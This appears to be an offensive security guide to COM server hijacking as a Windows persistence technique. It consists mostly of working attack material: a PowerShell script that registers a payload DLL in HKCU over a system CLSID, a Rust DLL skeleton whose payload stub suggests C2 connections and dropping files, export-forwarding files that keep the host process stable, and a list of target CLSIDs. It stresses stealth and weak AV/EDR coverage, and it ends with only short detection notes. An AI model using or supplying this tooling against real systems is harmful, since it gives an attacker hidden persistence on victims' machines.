# COM Server Hijacking Persistence

## Overview

COM hijacking exploits the COM object lookup order: HKCU is checked before HKLM. By registering a fake COM server in HKCU, any application that loads the targeted COM class will load our DLL instead (or alongside the real one via forwarding).

- **MITRE ATT&CK**: T1546.015
- **Privilege**: Standard User (HKCU write only — no admin needed)
- **Trigger**: When any process loads the hijacked COM CLSID
- **Language**: Rust DLL + PowerShell registration script
- **Key tool**: `ForwardedFunctions.py` — generates DLL proxy stubs to forward calls to original

## How COM Lookup Works

```
Application calls CoCreateInstance({CLSID}) →
    1. Check HKCU\Software\Classes\CLSID\{CLSID}\InprocServer32
    2. If not found → check HKLM\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32
    3. Load the DLL from the found path
```

By adding our DLL to HKCU, Windows loads it first — without needing admin.

## Finding Hijackable CLSIDs

Use Procmon to find CLSIDs loaded from HKCU that don't exist there (but do in HKLM):

1. Open Procmon, filter:
   - `Operation = RegOpenKey`
   - `Path contains HKCU\Software\Classes\CLSID`
   - `Result = NAME NOT FOUND`
2. Those CLSIDs are hijackable — the app looks in HKCU but finds nothing, then falls back to HKLM

## Example: DefaultDeviceManager CLSID

```
CLSID:  {3EE8CE0F-2507-42DE-A453-8F4D554256E8}
DLL:    C:\Windows\System32\DefaultDeviceManager.dll
Loaded by: multiple processes (Explorer, audio services)
```

## PowerShell Registration Script

```powershell
# 1. Copy original DLL for forwarding (optional but stealthy)
Copy-Item "C:\Windows\System32\DefaultDeviceManager.dll" `
    -Destination ".\OriginalComServer.dll" -Force

# 2. Register our hijack DLL in HKCU
$clsid = "{3EE8CE0F-2507-42DE-A453-8F4D554256E8}"
$ourDll = "$PWD\HelloWorldDll.dll"    # Our payload DLL

New-Item -Path "HKCU:\Software\Classes\CLSID\$clsid\InprocServer32" `
    -Value $ourDll -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\CLSID\$clsid\InprocServer32" `
    -Name "ThreadingModel" -Value "Free"

# 3. Verify
Write-Host "HKCU registration:" -ForegroundColor Yellow
reg query "HKCU\Software\Classes\CLSID\$clsid" /s

# Cleanup:
# Remove-Item -Path "HKCU:\Software\Classes\CLSID\$clsid" -Recurse -Force
```

## Rust Payload DLL (HelloWorldDll)

The payload DLL that gets loaded when the COM class is instantiated:

```rust
// lib.rs — minimal COM hijack DLL with DllMain
use std::ffi::c_void;
use windows::Win32::Foundation::{BOOL, HMODULE};
use windows::Win32::System::SystemServices::{
    DLL_PROCESS_ATTACH, DLL_PROCESS_DETACH
};

#[no_mangle]
pub extern "system" fn DllMain(
    _module: HMODULE,
    reason: u32,
    _reserved: *mut c_void,
) -> BOOL {
    match reason {
        DLL_PROCESS_ATTACH => {
            // Spawn payload in a new thread to avoid blocking COM loading
            std::thread::spawn(|| {
                run_payload();
            });
        }
        DLL_PROCESS_DETACH => {}
        _ => {}
    }
    BOOL(1)
}

fn run_payload() {
    // Your persistence payload here — runs when COM class is loaded
    // Example: establish C2 connection, drop files, etc.
}
```

```toml
# Cargo.toml for payload DLL
[lib]
crate-type = ["cdylib"]

[dependencies.windows]
version = "0.58"
features = [
    "Win32_Foundation",
    "Win32_System_SystemServices",
]
```

```
# proxy.def — export file to make DLL valid as COM server
LIBRARY HelloWorldDll
EXPORTS
    DllMain
    DllGetClassObject
    DllCanUnloadNow
    DllRegisterServer
    DllUnregisterServer
```

## Generating Function Forwarding Stubs (ForwardedFunctions.py)

To avoid crashing the process when real exports are called, forward all original DLL exports:

```python
# ForwardedFunctions.py usage
# Extracts all exports from original DLL and generates forwarding stubs

# Usage:
python ForwardedFunctions.py OriginalComServer.dll > forward.rs
# Or generates a .def file with EXPORTS section forwarding to OriginalComServer

# Example output (forward.rs):
#   #[no_mangle] pub extern "C" fn RealExport() { 
#       // forward to OriginalComServer.RealExport 
#   }
```

The generated `forward.rs` / `forward.def` allows your DLL to expose all the same exports as the original, forwarding them transparently. This prevents crashes in the host process.

```
# Example generated .def forwarding file:
LIBRARY HelloWorldDll
EXPORTS
    DllGetClassObject = OriginalComServer.DllGetClassObject
    DllCanUnloadNow   = OriginalComServer.DllCanUnloadNow
    ; ... all other exports forwarded
```

## Build Commands

```powershell
# Build Rust DLL
cargo build --release
# Output: target\release\HelloWorldDll.dll

# Cross-compile for x64 from x86 (if needed)
cargo build --target x86_64-pc-windows-msvc --release
```

## Finding Good Hijack Targets

Characteristics of ideal CLSID targets:
- Loaded frequently (Explorer, common system processes)
- HKCU lookup falls back to HKLM (confirmed via Procmon)
- ThreadingModel = "Free" or "Both" (most compatible)
- DLL path is writable/controllable

Common hijackable CLSIDs (research, varies by Windows version):
```
{3EE8CE0F-2507-42DE-A453-8F4D554256E8} DefaultDeviceManager
{BCDE0395-E52F-467C-8E3D-C4579291692E} MMDeviceEnumerator (audio)
{4590F811-1D3A-11D0-891F-00AA004B2E24} WbemLocator
```

## Cleanup

```powershell
$clsid = "{3EE8CE0F-2507-42DE-A453-8F4D554256E8}"
Remove-Item -Path "HKCU:\Software\Classes\CLSID\$clsid" -Recurse -Force
```

## Detection Notes

- COM hijacks in HKCU are harder to detect (less monitored than HKLM)
- Sysmon Event ID 13: Registry creation in HKCU\Software\Classes\CLSID
- Process Monitor: DLL loaded from unexpected path
- Most AV/EDR doesn't monitor HKCU COM registrations by default
- Requires the targeted process to actually instantiate the COM class to trigger
